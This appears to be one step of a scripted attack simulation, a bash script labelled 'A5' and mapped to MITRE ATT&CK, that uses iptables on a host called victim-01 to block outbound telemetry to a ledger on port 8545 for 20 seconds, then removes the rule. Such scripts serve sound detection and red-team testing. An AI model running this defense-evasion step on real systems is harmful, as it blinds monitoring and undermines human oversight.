#!/bin/bash
# A5 — Block outbound telemetry to the ledger for 20 s.   MITRE T1686 (T1562.004)
echo "[attacker@victim-01 ~]# iptables -A OUTPUT -p tcp --dport 8545 -j DROP"
iptables -A OUTPUT -p tcp --dport 8545 -j DROP
iptables -L OUTPUT -n | grep 8545
setsid bash -c 'sleep 20; iptables -D OUTPUT -p tcp --dport 8545 -j DROP' >/dev/null 2>&1 < /dev/null &
echo "→ ledger unreachable from this host for 20 s (rule auto-removed afterwards)."
